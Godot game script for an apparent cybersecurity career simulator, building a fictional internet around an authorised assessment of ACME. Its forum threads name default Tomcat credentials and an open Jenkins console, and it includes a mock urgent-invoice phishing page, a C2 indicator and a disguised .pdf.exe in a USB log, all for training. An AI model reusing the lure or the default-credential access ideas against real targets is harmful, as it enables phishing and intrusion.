	var previous := String(ladder[rank])
	career["rank"] = rank + 1
	career["salary"] = int(round(float(int(career["salary"]) * 1.12 / 500.0))) * 500
	var title := career_title()
	var unlock := _career_unlock(int(career["rank"]))
	if unlock != "":
		career["unlocks"].append(unlock)
	career_reviews.insert(0, {"date": "just now", "title": "Promotion · " + title, "detail": "Moved from " + previous + " to " + title + ". Salary adjusted to " + career_salary_text() + "."})
	user_role = title
	mail.append({"id": "m8", "from": "Priya Nair", "address": "priya.nair@vanta.security", "subject": "Promotion approved — " + title, "when": "now", "unread": true, "body": "Alex,\n\nThe review board approved your promotion to " + title + ". The new salary lands on the next payroll run.\n\nKeep the evidence standard where it is and the next conversation is about leading engagements.\n\nPriya", "attachments": []})
	announcements.insert(0, {"title": "Promotion announced · " + OSState.user_name, "author": "People Team", "when": "just now", "body": OSState.user_name + " has been promoted to " + title + " in " + String(career_path()["team"]) + "."})
	notify("Promoted to " + title + ".")
	career_changed.emit()
	return true

func _career_unlock(rank: int) -> String:
	match rank:
		2:
			return "Advanced assessment tooling"
		3:
			return "Engagement lead responsibilities"
		4:
			return "Principal consultant track"
	return ""

func choose_path(id: String) -> bool:
	_build_career()
	var target := {}
	for p in career_paths:
		if String(p["id"]) == id:
			target = p
	if target.is_empty():
		return false
	if String(career["path"]) == id:
		notify("You are already on the " + String(target["name"]) + " track.")
		return false
	career["path"] = id
	career["rank"] = 0
	career["unlocks"] = ["Standard assessment toolkit"]
	user_role = career_title()
	career_reviews.insert(0, {"date": "just now", "title": "Internal transfer · " + String(target["name"]), "detail": "Moved to " + String(target["team"]) + " as " + career_title() + ". Completed certifications are retained."})
	notify("Transfer recorded. You start as " + career_title() + ".")
	career_changed.emit()
	return true

func cert_by_id(id: String) -> Dictionary:
	_build_career()
	for c in certifications:
		if String(c["id"]) == id:
			return c
	return {}

func certification_count() -> int:
	_build_career()
	var count := 0
	for c in certifications:
		if String(c["earned"]) != "":
			count += 1
	return count

func cert_status(cert: Dictionary) -> Dictionary:
	_build_career()
	var studied := 0
	var missing: Array = []
	var topics: Array = cert["topics"]
	for t in topics:
		var topic: Dictionary = study_topics.get(String(t), {})
		if bool(topic.get("studied", false)):
			studied += 1
		else:
			missing.append(String(topic.get("title", String(t))))
	return {
		"topics": studied,
		"topics_total": topics.size(),
		"evidence": evidence.size(),
		"evidence_needed": int(cert["min_evidence"]),
		"reviewed": reviewed_vulns.size(),
		"reviewed_needed": int(cert["min_reviewed"]),
		"missing": missing,
		"earned": String(cert["earned"]) != "",
		"ready": studied >= topics.size() and evidence.size() >= int(cert["min_evidence"]) and reviewed_vulns.size() >= int(cert["min_reviewed"]),
	}

func take_cert_exam(id: String) -> bool:
	_build_career()
	var cert := cert_by_id(id)
	if cert.is_empty():
		return false
	if String(cert["earned"]) != "":
		notify(String(cert["name"]) + " is already earned.")
		return true
	var status := cert_status(cert)
	if not bool(status["ready"]):
		notify("The exam is not open yet. Study the remaining material and collect the required evidence.")
		return false
	cert["earned"] = "today"
	career_reviews.insert(0, {"date": "just now", "title": "Certification earned · " + String(cert["short"]), "detail": String(cert["name"]) + " exam passed."})
	notify("Certification earned · " + String(cert["name"]) + ".")
	career_changed.emit()
	return true

func study_topic(id: String) -> bool:
	_build_career()
	if not study_topics.has(id):
		return false
	var topic: Dictionary = study_topics[id]
	if bool(topic["studied"]):
		return false
	topic["studied"] = true
	topic["when"] = "just now"
	notify("Knowledge base studied · " + String(topic["title"]))
	career_changed.emit()
	return true

func study_count() -> int:
	_build_career()
	var count := 0
	for key in study_topics.keys():
		if bool(study_topics[key]["studied"]):
			count += 1
	return count

func record_scope_breach(target: String) -> void:
	_build_career()
	career["breaches"] = int(career.get("breaches", 0)) + 1
	career_reviews.insert(0, {"date": "just now", "title": "Scope breach logged", "detail": target + " is outside the agreed ACME assessment scope. Reported to the engagement lead."})
	notify("Scope breach logged · " + target + " is outside the agreed assessment scope.")
	career_changed.emit()

func career_history() -> Array:
	_build_career()
	return career_reviews.duplicate()

# ---------------------------------------------------------------------------
# Simulated internet
# ---------------------------------------------------------------------------

func _blk_h(text: String) -> Dictionary:
	return {"t": "h", "text": text}

func _blk_p(text: String) -> Dictionary:
	return {"t": "p", "text": text}

func _blk_li(text: String) -> Dictionary:
	return {"t": "li", "text": text}

func _blk_kv(k: String, v: String) -> Dictionary:
	return {"t": "kv", "k": k, "v": v}

func _blk_code(text: String) -> Dictionary:
	return {"t": "code", "text": text}

func _lnk(label: String, to: String) -> Dictionary:
	return {"label": label, "to": to}

func _add_page(key: String, site: String, path: String, title: String, tag: String, blocks: Array, links: Array = [], study: String = "") -> void:
	web_pages[key] = {"site": site, "path": path, "title": title, "tag": tag, "blocks": blocks, "links": links, "study": study}


# A pack owns the files its client folder holds. Moving them out of this
# function is what lets a clinic or a fintech sit in the same machine without
# reading ACME's scope document. A pack with no file list falls back to a short
# generic note, so a partial scenario still has something to open.
func _seed_pack_files(clients: Dictionary) -> void:
	var root := _add_folder(clients, client_folder_name())
	var files: Array = pack_value("files", [])
	if files.is_empty():
		_add_file(root, "scope_of_work.txt", "CLIENT: " + String(mission.get("client", "the client")) + "\nENGAGEMENT: " + String(mission.get("title", "Assessment")) + "\n\nThis folder holds the working papers for the engagement. The full scope arrives with the pack.\n")
		return
	for raw in files:
		var entry: Dictionary = raw
		var path := String(entry.get("path", ""))
		if path == "":
			continue
		var folder_path := parent_path(path)
		var folder := _ensure_folder(folder_path)
		if folder.is_empty():
			continue
		var name := path.get_file()
		var existing := child_by_name(folder, name)
		if existing.is_empty():
			_add_file(folder, name, String(entry.get("content", "")))
		else:
			existing["content"] = String(entry.get("content", ""))

# A pack can add its own sites and pages to the simulated internet. The block
# and link shapes match the ones the builder already draws, so a clinic portal
# is content, not a second web renderer.
func _merge_pack_web() -> void:
	for raw in (pack_value("web_sites", []) as Array):
		var site: Dictionary = raw
		if String(site.get("id", "")) == "" or not web_site(String(site["id"])).is_empty():
			continue
		if not site.has("tint"):
			site["tint"] = Color("#8b9dff")
		web_sites.append(site)
	for raw in (pack_value("web_pages", []) as Array):
		var page: Dictionary = raw
		var key := String(page.get("key", ""))
		if key == "":
			continue
		var blocks: Array = []
		for raw_block in (page.get("blocks", []) as Array):
			var block: Dictionary = raw_block
			match String(block.get("t", "p")):
				"h", "h2":
					blocks.append(_blk_h(String(block.get("text", ""))))
				"li":
					blocks.append(_blk_li(String(block.get("text", ""))))
				"kv":
					blocks.append(_blk_kv(String(block.get("k", "")), String(block.get("v", ""))))
				"code":
					blocks.append(_blk_code(String(block.get("text", ""))))
				_:
					blocks.append(_blk_p(String(block.get("text", ""))))
		var links: Array = []
		for raw_link in (page.get("links", []) as Array):
			var link: Dictionary = raw_link
			links.append(_lnk(String(link.get("label", "")), String(link.get("to", ""))))
		_add_page(key, String(page.get("site", "")), String(page.get("path", "/")), String(page.get("title", "Page")), String(page.get("tag", "Page")), blocks, links)


# Create every folder on a virtual path, so a pack can seed /Downloads or a
# nested evidence directory without the builder knowing the path.
func _ensure_folder(path: String) -> Dictionary:
	var node := _root
	for part in path.trim_prefix("/").split("/", false):
		var next := child_by_name(node, String(part))
		if next.is_empty():
			next = _add_folder(node, String(part))
		if String(next.get("type", "")) != "folder":
			return {}
		node = next
	return node

func _build_web() -> void:
	if _web_ready:
		return
	_web_ready = true
	_build_career()
	web_sites = [
		{"id": "acme", "name": "ACME Corporation", "url": "acme.example", "icon": "browser", "tint": Color("#8b9dff"), "tag": "Public website", "home": "acme/home", "note": "Client website and public information."},
		{"id": "intranet", "name": "VANTA Intranet", "url": "intranet.vanta.local", "icon": "shield", "tint": Color("#b197fc"), "tag": "Internal", "home": "intranet/home", "note": "Knowledge base, policies and people."},
		{"id": "techforum", "name": "TechForum", "url": "techforum.example", "icon": "notes", "tint": Color("#ff9f6e"), "tag": "Community", "home": "techforum/home", "note": "Public discussion board."},
		{"id": "devhub", "name": "DevHub", "url": "devhub.example", "icon": "code", "tint": Color("#5cd79a"), "tag": "Public website", "home": "devhub/home", "note": "Public code and issue tracker."},
		{"id": "threatlens", "name": "ThreatLens", "url": "threatlens.example", "icon": "search", "tint": Color("#b197fc"), "tag": "Public intel", "home": "threatlens/home", "note": "Public threat research and campaign tracking."},
		{"id": "invoices", "name": "ACME Invoices", "url": "acme-invoices.example", "icon": "mail", "tint": Color("#ff6b6b"), "tag": "Unverified domain", "home": "invoices/secure/pay", "note": "Domain from the invoice mail. Not an ACME property."},
	]
	web_pages = {}
	_add_page("acme/home", "acme", "/", "ACME Corporation", "Public website", [
		_blk_h("Building the future, one booking at a time"),
		_blk_p("ACME builds scheduling, payments and logistics software for 40,000 small businesses across three regions."),
		_blk_li("ACME Bookings — scheduling and customer records"),
		_blk_li("ACME Pay — embedded payments"),
		_blk_li("ACME Logistics — route planning and dispatch"),
		_blk_kv("Head office", "Bristol, United Kingdom"),
		_blk_kv("Security contact", "security@acme.example"),
	], [_lnk("About ACME", "acme/about"), _lnk("Services", "acme/services"), _lnk("Newsroom", "acme/news"), _lnk("Careers", "acme/careers"), _lnk("Security", "acme/security"), _lnk("Status", "acme/status")])
	_add_page("acme/security", "acme", "/security", "Security at ACME", "Public website", [
		_blk_h("Security at ACME"),
		_blk_p("ACME runs an external assessment every quarter. Report a suspected issue to the security team and include the affected domain, time and any request or response you captured."),
		_blk_kv("Contact", "security@acme.example"),
		_blk_kv("PGP key", "0xC0FFEE41 (fingerprint on request)"),
		_blk_kv("Response window", "Two business days"),
		_blk_p("Please do not test systems outside the published scope. The current assessment covers the booking platform, the build server and the engineering wiki."),
	], [_lnk("Back to home", "acme/home"), _lnk("Service status", "acme/status")])
	_add_page("acme/status", "acme", "/status", "ACME service status", "Public website", [
		_blk_h("All systems operational"),
		_blk_kv("Booking platform", "Operational"),
		_blk_kv("Payments", "Operational"),
		_blk_kv("Build pipeline", "Maintenance 2026-12-11 17:00–17:30"),
		_blk_kv("Engineering wiki", "Operational"),
		_blk_p("A certificate replacement is scheduled for the staging host on 11 December. The maintenance window is published here and in the change calendar."),
		_blk_p("Staging host: acme-cert-01.vanta.local. Contact the platform team through the security address if the maintenance window changes."),
	], [_lnk("Back to home", "acme/home"), _lnk("Security", "acme/security")])
	_add_page("acme/about", "acme", "/about", "About ACME", "Public website", [
		_blk_h("A booking platform built over twelve years"),
		_blk_p("ACME started in a single office in 2014 and now runs a booking platform used by service businesses in the UK, Ireland and the Netherlands."),
		_blk_kv("Founded", "2014"),
		_blk_kv("Employees", "310"),
		_blk_kv("Chief executive", "Marta Ellison"),
		_blk_p("The public booking application moved to a container platform in 2025. Operations are split between the Bristol office and a managed data centre."),
	], [_lnk("Back to home", "acme/home"), _lnk("Newsroom", "acme/news")])
	_add_page("acme/services", "acme", "/services", "ACME Services", "Public website", [
		_blk_h("Products for service businesses"),
		_blk_li("ACME Bookings — appointment scheduling, reminders and customer records"),
		_blk_li("ACME Pay — card payments and reconciliation"),
		_blk_li("ACME Logistics — route planning for field teams"),
		_blk_p("All products are delivered as web applications. Customers sign in through the ACME employee and customer portals."),
	], [_lnk("Back to home", "acme/home"), _lnk("Careers", "acme/careers")])
	_add_page("acme/news", "acme", "/news", "Newsroom", "Public website", [
		_blk_h("ACME strengthens platform security ahead of peak season"),
		_blk_p("Published this week — ACME has engaged VANTA Security to complete an external network assessment of its public booking platform before the December peak."),
		_blk_p("The assessment covers the public web tier, the staging certificate host and the externally reachable application tier. Findings will be reported to the platform team in January."),
		_blk_li("Booking platform migration completed in 2025"),
		_blk_li("New payments partnership announced"),
		_blk_li("ACME opens a second support centre"),
	], [_lnk("Back to home", "acme/home"), _lnk("About ACME", "acme/about")])
	_add_page("acme/careers", "acme", "/careers", "Careers at ACME", "Public website", [
		_blk_h("Work with us"),
		_blk_p("ACME is hiring platform engineers, support specialists and a security lead for the booking platform."),
		_blk_li("Platform engineer — Bristol or remote"),
		_blk_li("Application security lead — Bristol"),
		_blk_li("Customer support specialist — Amsterdam"),
		_blk_kv("Responsible disclosure", "security@acme.example (PGP on request)"),
	], [_lnk("Back to home", "acme/home"), _lnk("Services", "acme/services")])
	_add_page("techforum/home", "techforum", "/", "TechForum — infrastructure", "Community", [
		_blk_h("Infrastructure discussion board"),
		_blk_p("A public forum for administrators and engineers. Threads are archived after 90 days."),
		_blk_li("Tomcat manager exposed on 8080 — still a thing?"),
		_blk_li("Nginx default certificate in production, again"),
		_blk_li("Do you actually require SMB signing?"),
	], [_lnk("Tomcat manager thread", "techforum/tomcat"), _lnk("SMB signing thread", "techforum/smb"), _lnk("MySQL exposure thread", "techforum/mysql"), _lnk("Jenkins console thread", "techforum/jenkins")])
	_add_page("techforum/mysql", "techforum", "/thread/1155", "MySQL listener on the whole corporate LAN", "Community thread", [
		_blk_h("MySQL listener on the whole corporate LAN"),
		_blk_p("Posted by dba_anna: The booking database still binds to 0.0.0.0 and the firewall rule allows the entire 10.20.4.0/24 range. Every workstation can reach 3306."),
		_blk_p("Reply from sec_matt: Bind it to the application host, add TLS and make the rule application-tier only. A database on the workstation VLAN is a finding, not a convenience."),
		_blk_p("Reply from dba_anna: The app tier lives on acme-app-01 and acme-db-01 is the read replica. Both changes are queued for the December maintenance window."),
	], [_lnk("Back to the forum", "techforum/home"), _lnk("Tomcat manager thread", "techforum/tomcat")])
	_add_page("techforum/jenkins", "techforum", "/thread/1201", "Build server with no authentication — normal here?", "Community thread", [
		_blk_h("Build server with no authentication — normal here?"),
		_blk_p("Posted by pipeline_pete: Our Jenkins controller has security disabled because the old agents could not authenticate. The script console is reachable from the whole corporate LAN."),
		_blk_p("Reply from sec_matt: That is a remote code execution finding waiting for a reason. Enable authentication, remove anonymous script access and rotate the deploy key that ships to the application tier."),
		_blk_p("Reply from pipeline_pete: Agreed. It deploys to acme-app-01 as the jenkins account, so the blast radius is the booking platform."),
	], [_lnk("Back to the forum", "techforum/home"), _lnk("Tomcat manager thread", "techforum/tomcat")])
	_add_page("techforum/tomcat", "techforum", "/thread/1042", "Tomcat manager exposed on 8080 — still a thing?", "Community thread", [
		_blk_h("Tomcat manager exposed on 8080 — still a thing?"),
		_blk_p("Posted by netops_kat: I keep finding Tomcat manager consoles published on 8080 with the default admin:changeme account left in tomcat-users.xml. Two this month alone."),
		_blk_p("Reply from sec_matt: It is still the fastest way into an app tier. If the console is reachable from a workstation VLAN, assume the service account is already gone."),
		_blk_p("Reply from netops_kat: The fix is boring — rotate the account, remove manager-gui from service users, restrict /manager to the admin network."),
	], [_lnk("Back to the forum", "techforum/home")])
	_add_page("techforum/smb", "techforum", "/thread/0987", "Do you actually require SMB signing?", "Community thread", [
		_blk_h("Do you actually require SMB signing?"),
		_blk_p("Posted by fileserver_jon: Signing is optional on our file server because an old backup appliance broke with it enforced. What is everyone else doing?"),
		_blk_p("Reply from sec_matt: Optional signing means relay attacks stay possible. Enforce it and replace the appliance — that is the whole argument."),
	], [_lnk("Back to the forum", "techforum/home")])
	_add_page("devhub/home", "devhub", "/", "DevHub", "Public website", [
		_blk_h("Public repositories"),
		_blk_p("DevHub hosts open repositories and issue trackers for small teams."),
		_blk_li("acme-booking — ACME booking platform (public mirror)"),
		_blk_li("vanta-tools — internal assessment helper scripts"),
	], [_lnk("acme-booking", "devhub/acme-booking"), _lnk("vanta-tools", "devhub/vanta-tools"), _lnk("acme-booking issues", "devhub/issues/acme-booking")])
	_add_page("devhub/issues/acme-booking", "devhub", "/acme-booking/issues", "acme-booking — open issues", "Repository", [
		_blk_h("Open issues (4)"),
		_blk_li("#212 — Tomcat manager still accepts the default admin account (open, security)"),
		_blk_li("#219 — Staging certificate expired, renewal booked for 11 Dec (open, ops)"),
		_blk_li("#224 — Jenkins console reachable from the corporate LAN (open, security)"),
		_blk_li("#228 — MySQL listener allows the whole workstation range (open, database)"),
		_blk_p("Issues marked security are triaged by the platform team. The assessment is read-only; do not comment on or close issues during testing."),
	], [_lnk("Back to the repository", "devhub/acme-booking"), _lnk("Back to DevHub", "devhub/home")])
	_add_page("devhub/acme-booking", "devhub", "/acme-booking", "acme-booking — README", "Repository", [
		_blk_h("acme-booking"),
		_blk_p("Public mirror of the ACME booking platform configuration. Deployment notes are kept in the private repository."),
		_blk_code("server.tomcat.manager=/manager/html\nserver.tomcat.port=8080\nspring.datasource.url=jdbc:mysql://acme-db-01:3306/bookings"),
		_blk_p("Issues mention that the manager console is reachable from the corporate LAN and that the staging certificate is still the nginx default."),
	], [_lnk("Back to DevHub", "devhub/home")])
	_add_page("devhub/vanta-tools", "devhub", "/vanta-tools", "vanta-tools — README", "Repository", [
		_blk_h("vanta-tools"),
		_blk_p("Internal helper scripts for evidence collection and report assembly. The public mirror contains no client data."),
		_blk_code("./collect_evidence.sh --client " + client_folder_name() + " --output " + client_folder() + "/evidence"),
	], [_lnk("Back to DevHub", "devhub/home")])
	_add_page("intranet/home", "intranet", "/", "VANTA Intranet", "Internal", [
		_blk_h("Welcome back, " + user_name),
		_blk_p("The intranet holds the security knowledge base, delivery policies and the people directory. Everything here is simulated and safe to explore."),
		_blk_li("Security knowledge base — methodology, reporting, triage, threat intelligence"),
		_blk_li("Delivery handbook — scoping and authorisation"),
		_blk_li("People directory — teams and contacts"),
	], [_lnk("Knowledge base", "intranet/kb"), _lnk("Delivery policies", "intranet/policies"), _lnk("People directory", "intranet/people")])
	var people_blocks: Array = []
	for person in employees:
		people_blocks.append(_blk_kv(String(person["name"]), String(person["role"]) + " · " + String(person["team"])))
	_add_page("intranet/people", "intranet", "/people", "People directory", "Internal", people_blocks, [_lnk("Back to the intranet", "intranet/home")])
	_add_page("intranet/kb", "intranet", "/kb", "Security knowledge base", "Internal", [
		_blk_h("Security knowledge base"),
		_blk_p("Studying an article records it against your professional development and opens the related certification exam."),
		_blk_li("Engagement scoping and authorisation — Delivery"),
		_blk_li("Assessment methodology — Delivery"),
		_blk_li("Writing findings clients act on — Reporting"),
		_blk_li("Alert triage workflow — Operations"),
		_blk_li("Adversary emulation basics — Red team"),
		_blk_li("Evidence and log analysis — Operations"),
		_blk_li("Threat intelligence indicators — Intelligence"),
	], [_lnk("Scoping and authorisation", "intranet/kb/scope"), _lnk("Assessment methodology", "intranet/kb/methodology"), _lnk("Writing findings", "intranet/kb/reporting"), _lnk("Alert triage", "intranet/kb/triage"), _lnk("Adversary emulation", "intranet/kb/adversary"), _lnk("Evidence and logs", "intranet/kb/logs"), _lnk("Threat intelligence", "intranet/kb/threat-intel"), _lnk("Exposed application tiers", "intranet/kb/web"), _lnk("Build pipelines and credentials", "intranet/kb/cloud")])
	_add_page("intranet/kb/scope", "intranet", "/kb/scope", "Engagement scoping and authorisation", "Knowledge base", [
		_blk_h("Engagement scoping and authorisation"),
		_blk_p("An engagement starts with a signed scope. The scope names the target ranges, the testing window and the systems that are explicitly excluded."),
		_blk_li("Confirm the signed scope before active testing"),
		_blk_li("Record the testing window and the escalation contact"),
		_blk_li("Stop and report if a system is outside the agreed scope"),
		_blk_p("Scanning outside the scope is not a technical mistake, it is a contractual one. It is logged against your delivery record."),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "scope")
	_add_page("intranet/kb/methodology", "intranet", "/kb/methodology", "Assessment methodology", "Knowledge base", [
		_blk_h("Assessment methodology"),
		_blk_p("VANTA assessments follow a repeatable path: scope, discovery, service analysis, vulnerability review, evidence collection and reporting."),
		_blk_li("Discovery maps the reachable hosts and services"),
		_blk_li("Service analysis fingerprints versions and exposed interfaces"),
		_blk_li("Vulnerability review validates impact before anything is written up"),
		_blk_p("Every phase produces evidence. A finding without evidence is an opinion."),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "methodology")
	_add_page("intranet/kb/reporting", "intranet", "/kb/reporting", "Writing findings clients act on", "Knowledge base", [
		_blk_h("Writing findings clients act on"),
		_blk_p("A finding needs four things: what it is, how it was confirmed, what it means to the client and how to fix it."),
		_blk_li("Lead with the business impact, not the CVE"),
		_blk_li("Quote the evidence: request, response, log line, file"),
		_blk_li("Give remediation the client can schedule"),
		_blk_p("Executive summaries are written last, after the findings are complete."),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "reporting")
	_add_page("intranet/kb/triage", "intranet", "/kb/triage", "Alert triage workflow", "Knowledge base", [
		_blk_h("Alert triage workflow"),
		_blk_p("Triage answers three questions quickly: is the alert real, what is the blast radius and what should happen next."),
		_blk_li("Correlate the alert with host and identity logs"),
		_blk_li("Check whether the source or destination is known infrastructure"),
		_blk_li("Escalate with the evidence attached"),
		_blk_p("Close an alert only when the reason is written down. A closed alert with no note is a future incident."),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "triage")
	_add_page("intranet/kb/adversary", "intranet", "/kb/adversary", "Adversary emulation basics", "Knowledge base", [
		_blk_h("Adversary emulation basics"),
		_blk_p("Red team work reproduces adversary behaviour inside an authorised environment to measure detection, not to prove a point."),
		_blk_li("Define the behaviour and the expected detection"),
		_blk_li("Stay inside the authorised environment and time window"),
		_blk_li("Debrief the defenders with the telemetry, not the story"),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "adversary")
	_add_page("intranet/kb/logs", "intranet", "/kb/logs", "Evidence and log analysis", "Knowledge base", [
		_blk_h("Evidence and log analysis"),
		_blk_p("Logs answer the who, when and from where. Evidence files answer the what."),
		_blk_li("Filter by source, event ID and time before reading"),
		_blk_li("Hash collected artifacts so the evidence can be verified later"),
		_blk_li("Keep the original, work on a copy"),
		_blk_p("The Log Analyzer and Hash Calculator on this workstation produce evidence that lands in the engagement report."),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "logs")
	_add_page("intranet/kb/threat-intel", "intranet", "/kb/threat-intel", "Threat intelligence indicators", "Knowledge base", [
		_blk_h("Threat intelligence indicators"),
		_blk_p("Indicators are only useful with context: which campaign, which sector and how confident the source is."),
		_blk_li("An IP or domain on its own is a lead, not a conclusion"),
		_blk_li("Check indicators against captured traffic and alert history"),
		_blk_li("Record the source and the date with every indicator"),
	], [_lnk("Back to the knowledge base", "intranet/kb")], "threat-intel")
	_add_page("intranet/kb/web", "intranet", "/kb/web", "Assessing exposed application tiers", "Knowledge base", [
		_blk_h("Assessing exposed application tiers"),
		_blk_p("An application tier is more than its login page. Map the build pipeline, the deployment path and the credentials the service uses before you decide what the exposure means."),
		_blk_li("Find how the application is built and deployed"),
		_blk_li("Check admin consoles for default or missing authentication"),
		_blk_li("Follow the deploy account to see the blast radius"),
		_blk_p("The ACME build server is the example: an unauthenticated console on acme-ci-01 deploys straight to acme-app-01, so the exposure reaches the booking platform."),
	], [_lnk("Back to the knowledge base", "intranet/kb"), _lnk("Writing findings", "intranet/kb/reporting")], "web")
	_add_page("intranet/kb/cloud", "intranet", "/kb/cloud", "Build pipelines and credential scope", "Knowledge base", [
		_blk_h("Build pipelines and credential scope"),
		_blk_p("A pipeline credential is only as narrow as the account behind it. A deploy key that can write to every application host is an application-wide compromise, not a build issue."),
		_blk_li("Identify the account each pipeline step runs as"),
		_blk_li("List the hosts and repositories that account can write to"),
		_blk_li("Prefer short-lived, per-environment credentials"),
		_blk_p("Build servers and the credentials they store belong in the engagement scope. The ACME build server and its deploy account are covered by the current assessment."),
	], [_lnk("Back to the knowledge base", "intranet/kb"), _lnk("Engagement scoping", "intranet/kb/scope")], "cloud")
	_add_page("intranet/policies", "intranet", "/policies", "Delivery policies", "Internal", [
		_blk_h("Delivery policies"),
		_blk_li("Client data stays in the client folder under /Documents/Clients"),
		_blk_li("Testing stays inside the signed scope and window"),
		_blk_li("Evidence is hashed before it leaves the workstation"),
		_blk_li("Reports go to the engagement lead before the client"),
	], [_lnk("Back to the intranet", "intranet/home"), _lnk("Knowledge base", "intranet/kb"), _lnk("People directory", "intranet/people")])
	_add_page("threatlens/home", "threatlens", "/", "ThreatLens", "Public intel", [
		_blk_h("ThreatLens — campaign tracking"),
		_blk_p("Public research on financially motivated intrusion sets. Reports are written for defenders and published after the affected organisations are notified."),
		_blk_li("Luminous Mantle — invoice-themed phishing against finance teams"),
		_blk_li("Default credentials remain the most common initial access path"),
	], [_lnk("Luminous Mantle report", "threatlens/luminous-mantle")])
	_add_page("threatlens/luminous-mantle", "threatlens", "/luminous-mantle", "Luminous Mantle — campaign report", "Public intel", [
		_blk_h("Luminous Mantle"),
		_blk_p("First observed in October 2026. The campaign sends invoice-themed mail from finance-looking domains, then harvests credentials from a look-alike payment page."),
		_blk_kv("C2 address", "185.220.101.45"),
		_blk_kv("Look-alike domain", "update-checker.example"),
		_blk_kv("Invoice lure domain", "acme-invoices.example"),
		_blk_p("Organisations should block the indicators, warn finance teams and verify payment changes over a second channel. Never sign in to the look-alike page."),
		_blk_p("indicator confidence: high for the C2 address, medium for the look-alike domains"),
	], [_lnk("Back to ThreatLens", "threatlens/home")])
	_add_page("invoices/secure/pay", "invoices", "/secure/pay", "Confirm your payment details", "Unverified domain", [
		_blk_h("Invoice #88213 — immediate action required"),
		_blk_p("Our records show invoice #88213 remains unpaid. To avoid service suspension, confirm your payment details below within 24 hours."),
		_blk_kv("Invoice", "#88213"),
		_blk_kv("Amount", "£2,480.00"),
		_blk_kv("Deadline", "24 hours"),
		_blk_p("This page is not part of acme.example. The domain, urgency and request for payment details match the Luminous Mantle pattern described by ThreatLens. Close the page and report the mail."),
	], [_lnk("Back to the mail", "invoices/secure/pay")])

	_merge_pack_web()
	_merge_internet()

# --- Shared internet ------------------------------------------------------
# The pages in content/internet.json are content, not code: one search engine,
# one paste site, a code host, a company page and a profile that all name the
# same person, so a name found in one place leads to the others.
func _merge_internet() -> void:
	if _internet_ready:
		return
	_internet_ready = true
	var data := _load_internet_json()
	if data.is_empty():
		return
	for raw in data.get("sites", []):
		var site: Dictionary = raw
		site["tint"] = Color(String(site.get("tint", "#8b9dff")))
		web_sites.append(site)
	for raw in data.get("pages", []):
		var page: Dictionary = raw
		var key := String(page.get("key", ""))
		if key == "" or web_pages.has(key):
			continue
		var blocks: Array = []
		for raw_block in page.get("blocks", []):
			var block: Dictionary = raw_block
			match String(block.get("t", "p")):
				"h":
					blocks.append(_blk_h(String(block.get("text", ""))))
				"li":
					blocks.append(_blk_li(String(block.get("text", ""))))
				"kv":
					blocks.append(_blk_kv(String(block.get("k", "")), String(block.get("v", ""))))
				"code":
					blocks.append(_blk_code(String(block.get("text", ""))))
				_:
					blocks.append(_blk_p(String(block.get("text", ""))))
		var links: Array = []
		for raw_link in page.get("links", []):
			var link: Dictionary = raw_link
			links.append(_lnk(String(link.get("label", "")), String(link.get("to", ""))))
		web_pages[key] = {
			"site": String(page.get("site", "")),
			"path": String(page.get("path", "/")),
			"title": String(page.get("title", key)),
			"tag": String(page.get("tag", "Public website")),
			"blocks": blocks,
			"links": links,
			"study": "",
			"kind": String(page.get("kind", "page")),
			"user": String(page.get("user", "")),
			"domain": String(page.get("domain", "")),
		}
	for raw in data.get("index", []):
		web_index.append(raw)

func _load_internet_json() -> Dictionary:
	var path := "res://content/internet.json"
	if not FileAccess.file_exists(path):
		return {}
	var file := FileAccess.open(path, FileAccess.READ)
	if file == null:
		return {}
	var text := file.get_as_text()
	file.close()
	var parsed: Variant = JSON.parse_string(text)
	if typeof(parsed) != TYPE_DICTIONARY:
		return {}
	return parsed as Dictionary

func _web_url(key: String) -> String:
	var page := web_page(key)
	if page.is_empty():
		return ""
	var site := web_site(String(page.get("site", "")))
	return "http://" + String(site.get("url", "")) + String(page.get("path", "/"))

func _web_hit(key: String) -> Dictionary:
	var page := web_page(key)
	return {
		"key": key,
		"title": String(page.get("title", key)),
		"tag": String(page.get("tag", "")),
		"url": _web_url(key),
		"user": String(page.get("user", "")),
	}

# A search is a join, not a filter: the index maps a name or domain to the
# pages that mention it, then the page text catches anything else.
func web_search(query: String) -> Array:
	_build_web()
	var needle := query.strip_edges().to_lower()
	if needle == "":
		return []
	var hits: Array = []
	var seen: Dictionary = {}
	for raw in web_index:
		var entry: Dictionary = raw
		var term := String(entry.get("term", "")).to_lower()
		if term == "" or not (term.contains(needle) or needle.contains(term)):
			continue
		for raw_key in entry.get("pages", []):
			var key := String(raw_key)
			if seen.has(key) or web_page(key).is_empty():
				continue
			seen[key] = true
			hits.append(_web_hit(key))
	for key in web_pages.keys():
		if seen.has(String(key)):
			continue
		var page: Dictionary = web_pages[key]
		var hay := "%s %s %s %s" % [String(page.get("title", "")), String(page.get("tag", "")), String(page.get("user", "")), String(page.get("domain", ""))]
		for raw_block in page.get("blocks", []):
			var block: Dictionary = raw_block
			hay += " " + String(block.get("text", "")) + " " + String(block.get("v", ""))
		if hay.to_lower().contains(needle):
			seen[String(key)] = true
			hits.append(_web_hit(String(key)))
		if hits.size() >= 8:
			break
	return hits

# The browser records every page it opens. The forensics view reads this list,
# so the player can see what the simulated analyst actually visited.
func note_web_visit(key: String) -> void:
	if key == "":
		return
	var page := web_page(key)
	if page.is_empty():
		return
	if not web_history.is_empty() and String((web_history[0] as Dictionary).get("key", "")) == key:
		return
	web_history.push_front({
		"key": key,
		"title": String(page.get("title", key)),
		"url": _web_url(key),
		"kind": String(page.get("kind", "page")),
		"when": sim_clock_text(),
	})
	while web_history.size() > 40:
		web_history.pop_back()

func note_usb_event(device: String, action: String, path: String) -> void:
	usb_history.push_front({
		"device": device,
		"action": action,
		"path": path,
		"user": session_user(),
		"when": sim_clock_text(),
	})
	while usb_history.size() > 24:
		usb_history.pop_back()

func _build_forensics() -> void:
	if not usb_history.is_empty():
		return
	usb_history = [
		{"device": "SanDisk Ultra 32GB", "action": "connected", "path": "E:\\", "user": username, "when": "Yesterday 19:02"},
		{"device": "SanDisk Ultra 32GB", "action": "file written", "path": "E:\\invoice_88213.pdf.exe", "user": username, "when": "Yesterday 19:04"},
		{"device": "SanDisk Ultra 32GB", "action": "disconnected", "path": "E:\\", "user": username, "when": "Yesterday 19:11"},
	]

